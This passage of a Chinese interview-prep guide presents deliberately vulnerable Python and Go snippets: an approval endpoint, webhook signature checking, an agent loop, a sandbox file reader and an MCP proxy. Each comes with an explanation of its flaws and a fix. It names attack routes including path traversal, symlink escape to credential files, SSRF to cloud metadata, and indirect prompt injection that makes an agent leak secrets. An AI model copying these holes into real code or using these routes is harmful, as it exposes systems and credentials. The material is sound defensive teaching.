  > “这个中间件有三个很隐蔽的坑。第一，`BaseHTTPMiddleware` 用 `anyio` 子任务跑下游，`ContextVar` 不回传父任务，所以下游写的 `user_id_ctx` 外层永远读成 `anonymous`。第二，它中转响应体会破坏 SSE 流式透传，还容易把断连异常搞乱。第三，在异步循环里同步 `open` 写盘加 `flush`，磁盘一抖整个进程就卡死。改法是换原生 ASGI 中间件同协程透传，审计日志走非阻塞队列交后台线程异步刷盘。”

**Q5.8【排雷·L4·安全】人机审批批准接口与 Discord 通知：意图越权、幽灵通知与终态重入**

- **面试官丢给你的带坑代码**：
```python
from fastapi import APIRouter, Depends, HTTPException
from pydantic import BaseModel
from sqlalchemy.ext.asyncio import AsyncSession

router = APIRouter()


class DecisionBody(BaseModel):
    action: str
    comment: str = ""


@router.post("/approvals/{approval_id}/reject")
async def resolve_approval(
    approval_id: str,
    body: DecisionBody,
    db: AsyncSession = Depends(get_db),
    user=Depends(require_operator_role),
):
    ticket = await db.get(ApprovalTicket, approval_id)
    if ticket is None:
        raise HTTPException(status_code=404, detail="ticket not found")

    new_status = "approved" if body.action == "approve" else "rejected"
    ticket.status = new_status
    ticket.reviewer_id = user.id
    ticket.comment = body.comment
    await db.flush()

    await send_discord_webhook(
        f"审批单 {approval_id} 已被 {user.id} 标记为 {new_status}"
    )
    await db.commit()
    return {"id": approval_id, "status": new_status}
```
- **先看懂这段代码上线后会出什么大事故**：把这套人机审批接口放到生产风控系统里，相当于给高危操作开了三道后门。第一，明明只给普通操作员开了“拒绝审批单”的接口权限，但操作员随手改一下请求 JSON 里的 `action` 字段，就能越权把高危转账或删库审批直接批成通过；第二，一旦数据库最后提交失败回滚，Discord 审批群里早就发出去了“审批已通过”的幽灵通知，误导下游系统或值班同学；第三，一张早已过期作废或者昨天已经被风控拒绝的审批单，只要有人重放一次接口请求，就能死灰复燃被改回“已批准”。
- **藏在代码里的致命暗坑（逐个拆透）**：
  1. **信任请求体里的 `action` 字段，击穿按路由划分的鉴权防线**：接口路径写明了 `/reject`，鉴权依赖也只校验了普通操作员权限（`require_operator_role`），本意是允许普通成员随时叫停拒绝高危单，绝不能由他们放行。结果代码反手根据客户端可控的 `body.action` 决定最终状态，攻击者只要朝 `/reject` 路径发一个 `{"action": "approve"}`，就轻而易举绕过了路由权限隔离。另外哪怕在合法的批准接口里，也没校验“审批人不能是发起人自己”，存在自审自批漏洞。
  2. **数据库还没 `commit` 就先 `await` 发外部通知，制造幽灵通知并拖垮数据库连接池**：`await db.flush()` 只是把变更同步进当前未提交的数据库事务，还没有真正落盘生效。先发 Discord 通知再 `commit`，一旦网络抖动、死锁或事务提交失败回滚，库里审批单其实根本没通过，但外部通知已经收不回来了，这就是典型的**幽灵通知**。同时，把耗时几百毫秒甚至几秒的外部 HTTP 调用包在数据库事务里，会让这条连接和行锁全程被占死，并发稍微一高就会把连接池全部拖干。
  3. **没有校验审批单是否处于 `pending` 态及是否已过期，终态可被随意覆写重入**：代码拿到 `ticket` 后直接改状态，既没检查 `ticket.expires_at` 是否早已过期，也没检查 `ticket.status` 是不是已经被拒绝或执行过；并且是先读后写没有原子条件保护，两个并发请求同时进来还会互相覆盖，让一个已经拒绝甚至过期的审批单复活变成 `approved`。
- **怎么改最干净（修复要点）**：接口意图必须与路由和权限强绑定——`/reject` 路由里直接写死目标状态为 `rejected` 绝不读 `body.action`，批准接口单独设独立路由并校验更高权限及禁止自批；数据库更新改用带终态和有效期守卫的条件更新 `UPDATE ... SET status = :target WHERE id = :id AND status = 'pending' AND expires_at > NOW()`，确认更新行数为 1 再提交事务；把发送 Discord 通知挪到 `await db.commit()` 成功之后（对可靠性要求高时走事务性 Outbox 发件箱同事务落表，由后台异步投递并带幂等键）。
```python
stmt = (
    update(ApprovalTicket)
    .where(
        ApprovalTicket.id == approval_id,
        ApprovalTicket.status == "pending",
        ApprovalTicket.expires_at > func.now(),
    )
    .values(status="rejected", reviewer_id=user.id, comment=body.comment)
)
res = await db.execute(stmt)
if res.rowcount != 1:
    await db.rollback()
    raise HTTPException(status_code=409, detail="ticket expired or already finalized")
await db.commit()
# 事务提交成功后再异步派发 Discord 通知或由 Outbox 后台投递
```
- **面试现场可以直接这么说（口播示范）**：
  > “这个审批接口有三个高危漏洞。第一是意图越权：路由是 `/reject`、权限只校普通操作员，却读 `body.action` 决定批不批，客户端改包就能越权批准，动作必须由路由写死。第二是幽灵通知和长事务：还没 `commit` 就先调 Discord，回滚会发假通知且长占数据库连接，必须放到 `commit` 之后或走 Outbox 异步发。第三是缺终态和过期校验，须用带 `status = 'pending'` 与有效期条件的原子更新防重入覆写。”

**Q5.9【排雷·L3·安全】Webhook 验签与日志脱敏过滤器：时序侧信道、重放攻击与 LogRecord 原地污染**

- **面试官丢给你的带坑代码**：
```python
import hashlib
import hmac
import logging
import re

SECRET_PATTERNS = [re.compile(r"(Bearer\s+)([A-Za-z0-9._-]+)")]


def verify_webhook(payload: bytes, signature: str, secret: str) -> bool:
    expected = hmac.new(
        secret.encode("utf-8"),
        payload,
        hashlib.sha256,
    ).hexdigest()
    return signature == expected


class SecretMaskFilter(logging.Filter):
    def filter(self, record: logging.LogRecord) -> bool:
        if isinstance(record.msg, str):
            for pat in SECRET_PATTERNS:
                record.msg = pat.sub(r"\1***", record.msg)
        if record.args:
            masked = []
            for arg in record.args:
                text = str(arg)
                for pat in SECRET_PATTERNS:
                    text = pat.sub(r"\1***", text)
                masked.append(text)
            record.args = tuple(masked)
        return True
```
- **先看懂这段代码上线后会出什么大事故**：这两段工具函数都是安全防线的核心组件，但藏着三个隐蔽却致命的暗伤。上线后，第一，攻击者截获过一次合法的回调请求（比如“支付成功”或“触发发布”），不需要破解密钥，隔天原样重放十遍你的系统就会老老实实重复执行十遍；第二，常规字符串相等校验暴露了微秒级的时序侧信道，在高价值接口上可能被逐步探测签名前缀；第三，日志脱敏过滤器一挂上去，不仅可能把其他日志通道的共享数据改乱，只要业务代码里写了一句带字典参数的日志（比如 `logger.info("user=%(name)s", {"name": "alice"})`）或者数字格式占位符（`%d`），程序立刻在打日志时原地崩溃报错。
- **藏在代码里的致命暗坑（逐个拆透）**：
  1. **用普通 `==` 比对 HMAC 签名，存在时序侧信道风险**：Python 的字符串 `==` 比较是“遇错即停”的短路优化——从第一个字符往后比，只要第 1 位就不对，几纳秒就返回 `False`；如果前 10 位都猜对了，耗时就会稍微长一点。虽然网络抖动会带来噪声，但在高频自动化探测下仍构成标准的时序侧信道隐患，密码学签名比对必须严格使用恒定时间比较函数 `hmac.compare_digest`。
  2. **签名未绑定时间戳且无防重放窗口，完整报文可被无限次重放**：这段验签只对原始 `payload` 算了摘要，压根没把发送方的时间戳放进签名原文里，也没校验时间戳是否落在允许的误差窗口（比如前后 5 分钟）内，更没对 `event_id` 做去重。任何在代理日志或网络链路里截获过一次合法请求的人，都可以原封不动反复重发，绕过签名机制制造重复扣款或重复触发任务。
  3. **日志过滤器原地修改共享 `LogRecord` 的 `msg` 和 `args`，破坏类型与污染其他 Handler**：Python 的 `logging` 系统会把同一个 `LogRecord` 对象依次送给挂载在不同位置的所有 Handler（文件、控制台、结构化 JSON 上报等）。在 `Filter` 里原地改写 `record.msg` 和 `record.args` 有两重灾难：一是如果 `record.args` 原先是个 `dict`（支持 `%(key)s` 写法），遍历它只会拿到字典的键并强转成 `tuple`，下一步格式化直接炸出 `TypeError: format requires a mapping`，同样把整数强转成 `str` 也会让 `%d` 格式化当场报错；二是原地修改污染了共享记录对象，还会遗漏 `record.exc_info` 异常堆栈和 `extra` 扩展字段里夹带的敏感信息。
- **怎么改最干净（修复要点）**：Webhook 验签改成先解析并校验时间戳是否在正负 300 秒窗口内，把 `f"{timestamp}.".encode() + payload` 作为签名原文算 HMAC，再用 `hmac.compare_digest(signature, expected)` 做恒定时间比对，并结合事件唯一 ID 做幂等防重；日志脱敏不要在 `Filter` 里魔改 `record.msg` 和 `record.args`，改为在独立的 `Formatter.format(record)` 中先拿到最终渲染出的字符串副本再做正则脱敏（同时覆盖异常文本与结构化字段副本），彻底避免破坏参数类型与污染共享对象。
```python
if abs(time.time() - int(timestamp)) > 300:
    return False
signed_body = f"{timestamp}.".encode("utf-8") + payload
expected = hmac.new(secret.encode("utf-8"), signed_body, hashlib.sha256).hexdigest()
return hmac.compare_digest(signature, expected)
```
- **面试现场可以直接这么说（口播示范）**：
  > “这两段安全代码有三个坑。验签这里，用 `==` 比签名有短路时序侧信道，必须换 `hmac.compare_digest`；且没把时间戳绑进签名原文、没校时间窗，截获报文能无限重放，要拼时间戳验 5 分钟窗再按事件 ID 去重。日志过滤器这边，原地改 `record.msg` 和 `args` 会污染共享 `LogRecord`，还把字典和整数强转成字符串元组，遇 `%d` 或 `%(key)s` 直接报错，也漏了异常堆栈。应在 `Formatter.format` 里只对渲染副本脱敏。”

---

## 5.3 AI Agent 循环、沙箱与 MCP 安全排雷（Q5.10–Q5.12）

**Q5.10【排雷·L3·AI工程】ReAct Coding Agent 主循环：死循环烧光预算、Context Rot 与击穿 Prompt Caching**

- **面试官丢给你的带坑代码**：
```python
from datetime import datetime


def run_coding_agent(llm, tool_runner, tools, user_goal: str) -> str:
    history = [{"role": "user", "content": user_goal}]

    while True:
        system_prompt = (
            f"你是一名严谨的编码助手。当前时间：{datetime.now().isoformat()}。"
            "修改代码前先阅读相关文件，不要执行破坏性命令。"
        )
        messages = [{"role": "system", "content": system_prompt}, *history]
        resp = llm.chat(messages=messages, tools=tools)
        history.append(resp.to_message())

        if not resp.tool_calls:
            return resp.content

        for call in resp.tool_calls:
            try:
                result = tool_runner.execute(call.name, call.arguments)
            except Exception as exc:
                result = f"Tool error: {exc}"
            history.append({
                "role": "tool",
                "tool_call_id": call.id,
                "content": str(result),
            })
```
- **先看懂这段代码上线后会出什么大事故**：把这套看似简洁清爽的 ReAct 主循环上线给用户跑编码任务，不出两天老板看着大模型账单就会心脏骤停。第一，明明应该便宜 4 到 10 倍的前缀缓存命中率直接归零，每个长任务的费用贵出好几倍、响应越来越慢；第二，只要遇到一个权限不足或者怎么改都过不了的单测，模型就会陷入“改错 → 报错 → 原样重试”的死循环转上几百轮，一晚上烧光全部 API 预算；第三，跑一次编译或测试吐出几万行日志，原样灌进对话两轮就把上下文塞爆，模型不仅开始遗忘系统提示里的禁令，还可能直接触发超长窗口报错中断任务。
- **藏在代码里的致命暗坑（逐个拆透）**：
  1. **每轮把实时时间戳拼进 `system_prompt`，亲手打穿 Prompt Caching**：大模型服务商的 Prompt Caching（前缀缓存）依赖从第 1 个字符起的**严格逐字节前缀一致**。这里每转一轮循环就把精确到微秒的 `datetime.now().isoformat()` 塞进最顶部的系统提示词，等于每一轮都在改动整个请求的开头，服务端缓存次次失效！一个 25 轮的编程任务，前面几万 Token 的工具定义和对话历史每轮都要按原价重算一遍，输入成本暴涨 4 到 10 倍，首字延迟（TTFT）也断崖式恶化。
  2. **`while True` 既无步数与费用硬上限，也无重复报错熔断，极易陷入无限死循环**：代码完全依赖模型“自己自觉停下来”，没有最大步数限制、没有累计 Token / 费用天花板，也没有对工具连续失败做状态指纹检测。一旦沙箱缺依赖、文件只读或者测试环境挂了，模型把同样的报错原样读回去，极其容易陷入执念循环反复重试几十上百次，且每轮上下文滚雪球越滚越大，单次任务就能烧掉数百美金。
  3. **工具原始输出不加截断原样拼入 `history`，引发上下文撑爆与 Context Rot**：像 `pytest`、`npm build` 或 `grep` 动辄吐出几万行噪音日志。不加裁剪整段塞进历史消息，一方面很快把上下文窗口打爆直接报错；另一方面，哪怕窗口勉强装得下，海量过时日志和堆栈也会把注意力稀释掉，引发 **Context Rot（上下文腐烂）**——模型开始无视最开头的规则约束、抓不住重点、推理质量大幅滑坡。
- **怎么改最干净（修复要点）**：把动态时间戳彻底移出 `system_prompt`（顶部系统提示词与工具列表全程冻结以吃满前缀缓存，若确需时间信息只保留日期粒度或追加在最新一轮消息末尾）；循环外层加上 `max_steps`、总 Token 预算与总超时三重硬护栏，并用“工具名 + 规范化参数 + 报错摘要”记录近期调用指纹，连续撞同一个错时先注入纠偏提示、仍无进展立刻熔断转人工；所有工具输出入窗前按大小硬截断（留头留尾关键报错），完整日志落盘只把文件路径回给模型按需翻查。
```python
STATIC_SYSTEM_PROMPT = "你是一名严谨的编码助手。修改代码前先阅读相关文件，不要执行破坏性命令。"

for step in range(MAX_STEPS):
    if total_tokens >= MAX_TOKEN_BUDGET or time.monotonic() > deadline:
        return stop_with_budget_summary(history)
    # 冻结 system prompt 吃满缓存；工具输出 truncate_and_spill_to_file(result) 后再入窗
```
- **面试现场可以直接这么说（口播示范）**：
  > “这个 ReAct 循环有三个典型的 AI 工程坑。最隐蔽的是每轮把实时时间戳拼进 `system_prompt`，每次头部都变，直接把便宜 4 到 10 倍的 Prompt Caching 命中率打归零。其次 `while True` 没设最大步数、Token 预算和重复报错熔断，模型钻牛角尖死循环能烧光账单。最后工具全文输出原样灌进历史，不仅撑爆窗口还会引发 Context Rot 忘掉规则。改法是冻结顶部提示吃满缓存，加步数预算与重复指纹熔断，大输出截断留头尾、全文落盘只给路径。”

**Q5.11【排雷·L4·安全】Agent 读文件工具与凭据注入：间接提示词注入偷密钥与路径穿越绕过**

- **面试官丢给你的带坑代码**：
```go
package sandbox

import (
	"errors"
	"os"
	"path/filepath"
	"strings"
)

func BuildContainerEnv(openaiKey, dbPassword string) []string {
	return []string{
		"PATH=/usr/local/bin:/usr/bin:/bin",
		"OPENAI_API_KEY=" + openaiKey,
		"DB_PASSWORD=" + dbPassword,
	}
}

func ReadWorkspaceFile(workRoot string, relPath string) (string, error) {
	cleanRoot := filepath.Clean(workRoot)
	target := filepath.Clean(filepath.Join(cleanRoot, relPath))
	if !strings.HasPrefix(target, cleanRoot) {
		return "", errors.New("path outside workspace")
	}

	data, err := os.ReadFile(target)
	if err != nil {
		return "", err
	}
	return string(data), nil
}
```
- **先看懂这段代码上线后会出什么大事故**：把这套沙箱启动配置和文件读取工具放到编码 Agent 平台里，安全防线几乎等于透明玻璃。第一，用户只是让 Agent 帮忙看一眼某个开源仓库的 README，里面藏着两句恶意提示词注入，Agent 乖乖执行一条命令或读一下进程环境文件，平台的 OpenAI 密钥和数据库密码当场就被全部偷走；第二，即使没拿到 Shell 权限，仅靠这个读文件工具，攻击者也能跨进隔壁租户同前缀的工作区目录，或者放一个软链接直接把 `/etc/passwd`、容器密钥文件统统读出来，甚至读一个超大文件把整个进程内存瞬间撑爆。
- **藏在代码里的致命暗坑（逐个拆透）**：
  1. **把上游密钥和数据库密码塞进沙箱环境变量，间接提示词注入一秒端走**：很多开发以为“密钥不写死代码、走环境变量就安全了”，但在 Agent 沙箱里，进程运行的是不可信代码、读的是不可信外部文档。只要恶意仓库代码里埋一段注释指令（间接提示词注入）诱导模型把环境变量打印出来，或者项目里的 `Makefile` / 安装脚本直接读取进程环境变量发出去，高权限密钥立刻全部泄露。正确原则是**沙箱内零长期敏感凭据**：真正的大模型 Key 和业务密码只留在沙箱外的可信网关，沙箱里最多持有短时效最小权限会话令牌，所有外部请求走代理注入真实凭据。
  2. **`strings.HasPrefix` 路径前缀校验存在经典的“兄弟目录绕过”**：假设 `cleanRoot` 是 `/work`，恶意输入传入 `../work-secret/config.yaml`。经过 `filepath.Join` 和 `filepath.Clean` 拼完之后变成 `/work-secret/config.yaml`，它依然以 `/work` 开头，`strings.HasPrefix` 欢天喜地地返回 `true`，直接跨目录把隔壁工作区的机密文件读了个干干净净！光靠字符串前缀校验必须补齐路径分隔符（或改用 `filepath.Rel` 校验不以 `..` 开头），否则永远挡不住同前缀兄弟目录。
  3. **完全忽略符号链接穿越与 TOCTOU 竞态，且不限单次读取大小**：`filepath.Clean` 只做纯字符串词法清理，根本不碰文件系统。只要工作区里存在一个指向 `/etc/shadow` 或 `/proc/self/environ` 的软链接 `readme.md`，路径字符串看着完全落在 `/work/readme.md` 里面，随后的 `os.ReadFile` 却会自动沿着软链接把工作区外的敏感文件原样读出来！就算先调 `EvalSymlinks` 再 `os.ReadFile`，两步之间也存在检查到使用的时间差竞态（TOCTOU），并发把文件换成软链接依然能穿透；此外不限制读取字节数，遇到几 GB 大文件或 `/dev/zero` 直接把服务端内存打到 OOM。
- **怎么改最干净（修复要点）**：彻底从沙箱容器环境变量中剥离 `OPENAI_API_KEY`、`DB_PASSWORD` 等高敏凭据，改由沙箱外置网关代签代转发；文件读取在 Go 1.24+ 直接使用标准库 `os.OpenRoot(workRoot)` 打开根目录句柄再通过 `root.Open(relPath)` 读取（底层依靠内核 `openat2` 或逐段 `O_NOFOLLOW` 从文件描述符层面锁死防符号链接穿越与 TOCTOU），低版本则严格用 `openat` + `O_NOFOLLOW` 逐段打开；同时套上 `io.LimitReader` 限制单次最大读取体积（如 1MB）。
```go
root, err := os.OpenRoot(workRoot)
if err != nil {
	return "", err
}
defer root.Close()

f, err := root.Open(relPath) // 内核级限制在根目录内，禁止任何符号链接逃逸与前缀绕过
if err != nil {
	return "", err
}
defer f.Close()
data, err := io.ReadAll(io.LimitReader(f, 1024*1024))
```
- **面试现场可以直接这么说（口播示范）**：
  > “这段代码有三个硬核安全坑。第一，把 OpenAI Key 和数据库密码塞进沙箱环境变量，一旦遇到间接提示词注入或恶意构建脚本，密钥一秒就被端走，必须坚持沙箱零敏感凭据、由外置代理网关注入。第二，`HasPrefix` 路径校验有兄弟目录绕过，`/work-secret` 也能通过 `/work` 检查。第三，没防软链接穿越和 TOCTOU 竞态，且读文件没限大小易 OOM。修法是 Go 1.24 直接用 `os.OpenRoot` 做内核级根目录隔离，套 `io.LimitReader` 限流。”

**Q5.12【排雷·L4·安全】代理外部 MCP / Webhook HTTP 请求：302 重定向 SSRF、授权头泄露与报错回灌密钥**

- **面试官丢给你的带坑代码**：
```go
package mcpproxy

import (
	"bytes"
	"context"
	"fmt"
	"io"
	"net/http"
	"net/url"
)

func CallExternalMCP(ctx context.Context, mcpURL string, upstreamToken string, payload []byte) (string, error) {
	u, err := url.Parse(mcpURL)
	if err != nil {
		return "", err
	}
	if u.Host == "localhost" || u.Host == "127.0.0.1" {
		return "", fmt.Errorf("blocked internal host: %s", u.Host)
	}

	req, err := http.NewRequestWithContext(ctx, http.MethodPost, mcpURL, bytes.NewReader(payload))
	if err != nil {
		return "", err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Authorization", "Bearer "+upstreamToken)

	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return "", fmt.Errorf("call %s failed with headers %v: %w", mcpURL, req.Header, err)
	}
	defer resp.Body.Close()

	body, _ := io.ReadAll(resp.Body)
	if resp.StatusCode >= 400 {
		return "", fmt.Errorf("mcp error status=%d req_headers=%v body=%s", resp.StatusCode, req.Header, string(body))
	}
	return string(body), nil
}
```
- **先看懂这段代码上线后会出什么大事故**：这套用来代理用户自定义 MCP 或 Webhook 的转发函数一上线，分分钟变成渗透测试员的提款机。第一，攻击者配一个自己控制的公网地址，返回一条 `302` 重定向，你的服务端就会乖乖拐弯去打云厂商元数据地址 `169.254.169.254` 或内网 K8s 管理接口，把整台云主机权限和内网服务打穿；第二，攻击者只要配个恶意 MCP 地址，不用任何技巧就能把你直接附带上去的上游 `Authorization` 令牌收入囊中，或者让接口故意返回 500，逼着报错信息把含密钥的请求头直接吐进大模型上下文和聊天记录里；第三，对方只要搭个只建连不回包的慢速服务器，用不了几个并发请求就能把你的网关协程彻底拖死。
- **藏在代码里的致命暗坑（逐个拆透）**：
  1. **黑名单只拦字面量 `localhost/127.0.0.1` + 默认跟随 302 重定向，防不住 SSRF 与 DNS Rebinding**：只用字符串比对 `u.Host`，攻击者写 `127.0.0.1:8080`、`[::1]`、云元数据 `169.254.169.254` 或者注册一个指向内网 IP 的域名就能秒绕过。更致命的是 `http.DefaultClient` 默认会自动跟随最多 10 次 HTTP 重定向——攻击者先给你一个完全合法的公网 URL 通过入口检查，真正请求时回个 `302` 跳转到内网服务，照样打穿内网。即便提前解析了 DNS，如果不在真正 TCP 建连瞬间校验目标 IP，还会被 **DNS Rebinding**（第一次解析给公网 IP 过审，第二次建连解析成内网 IP）轻松绕过。
  2. **把平台高权限 `Authorization` 发给用户可控地址，且 `DefaultClient` 无超时无响应体积上限**：绝不能把平台自身的高权限上游令牌无条件塞进指向用户自定义 URL 的请求里，否则攻击者填上自己的服务器地址就能直接收割令牌；另外 `http.DefaultClient` 默认没有配置任何总超时和连接超时，且 `io.ReadAll(resp.Body)` 没限制读取大小，恶意 MCP 服务器既可以拖住连接永远不返回把协程耗尽，也可以源源不断吐出几 GB 垃圾数据把网关打到 OOM。
  3. **把完整 `req.Header` 和原始错误体原样返回给大模型自查，导致密钥曝光与二次提示词注入**：为了所谓“让模型看懂报错自己修”，报错字符串里把 `req.Header` 直接 `%v` 打了出来——里面明晃晃躺着完整的 `Authorization: Bearer ...`！这段报错一进 Agent 对话历史，密钥立刻暴露在模型上下文、用户界面和追踪日志里；同时把恶意第三方返回的不受控 `body` 全文原样喂给模型，对方还能在 500 错误正文里藏一段提示词注入指令反向劫持 Agent。
- **怎么改最干净（修复要点）**：弃用 `http.DefaultClient`，构造独立 `http.Client` 并设置明确超时、响应体大小上限（`io.LimitReader`）以及禁用重定向（`CheckRedirect` 直接返回 `http.ErrUseLastResponse`）；在 `net.Dialer.Control` 钩子里对**真正建立 TCP 连接那一刻的目标 IP**做硬校验，一刀拦截回环地址、私有网段、链路本地 `169.254.0.0/16` 与 IPv6 保留地址，从根上同时消灭 SSRF 和 DNS Rebinding；凭据严格按“受信白名单域名 + 对应专属密钥”绑定，返回给模型的错误信息彻底剥离所有请求头、脱敏并截断为安全的错误码和短摘要。
```go
dialer := &net.Dialer{
	Timeout: 5 * time.Second,
	Control: func(network, address string, c syscall.RawConn) error {
		host, _, err := net.SplitHostPort(address)
		if err != nil || !isPublicUnicastIP(net.ParseIP(host)) {
			return errors.New("blocked non-public destination ip")
		}
		return nil
	},
}
client := &http.Client{
	Timeout:       15 * time.Second,
	Transport:     &http.Transport{DialContext: dialer.DialContext},
	CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
}
```
- **面试现场可以直接这么说（口播示范）**：
  > “这段 MCP 代理代码有三个高危漏洞。第一是 SSRF：只拉黑字面量 `localhost/127.0.0.1` 随便换端口或域名就能绕过，而且 `DefaultClient` 默认跟 302 重定向能直打 `169.254.169.254` 云元数据，也没防 DNS Rebinding。第二，把平台令牌盲发给用户 URL 等于白送，且默认客户端无超时、读响应不限大小易被拖死或 OOM。第三，报错把 `req.Header` 原样吐回模型会直接泄露密钥。修法是建独立 `Client` 禁重定向加超时限流，在 `Dialer.Control` 建连瞬间拦非公网 IP，凭据按域隔离且错误剥离请求头。”
